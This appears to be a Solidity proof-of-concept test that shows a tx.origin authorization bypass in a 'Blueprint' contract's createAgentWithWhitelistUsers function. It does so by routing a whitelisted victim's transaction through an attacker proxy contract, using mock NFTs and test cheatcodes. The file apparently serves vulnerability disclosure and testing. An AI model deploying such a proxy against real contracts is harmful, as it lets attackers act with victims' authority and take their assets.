// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

interface IBlueprint_9008_L08_r1 {
    function createAgentWithWhitelistUsers(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        uint256 tokenId
    ) external returns (bytes32);
}

contract AttackerProxy_9008_L08_r1 {
    function spoof(
        address bp,
        bytes32 projectId,
        string memory base64Proposal,
        address worker,
        string memory serverURL,
        uint256 tokenId
    ) external {
        IBlueprint_9008_L08_r1(bp).createAgentWithWhitelistUsers(projectId, base64Proposal, worker, serverURL, tokenId);
    }
}

contract Exploit_9008_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);

        blueprint.addWhitelistAddress(victim);

        AttackerProxy_9008_L08_r1 proxy = new AttackerProxy_9008_L08_r1();
        address attacker = address(0xBAD);
        _attacker(attacker);

        vm.prank(victim);
        bool ok = true;
        try proxy.spoof(address(blueprint), bytes32(uint256(1)), "proposal", address(0), "url", 1) {
        } catch {
            ok = false;
        }

        assertTrue(ok, "tx.origin bypass did not work");
    }
}
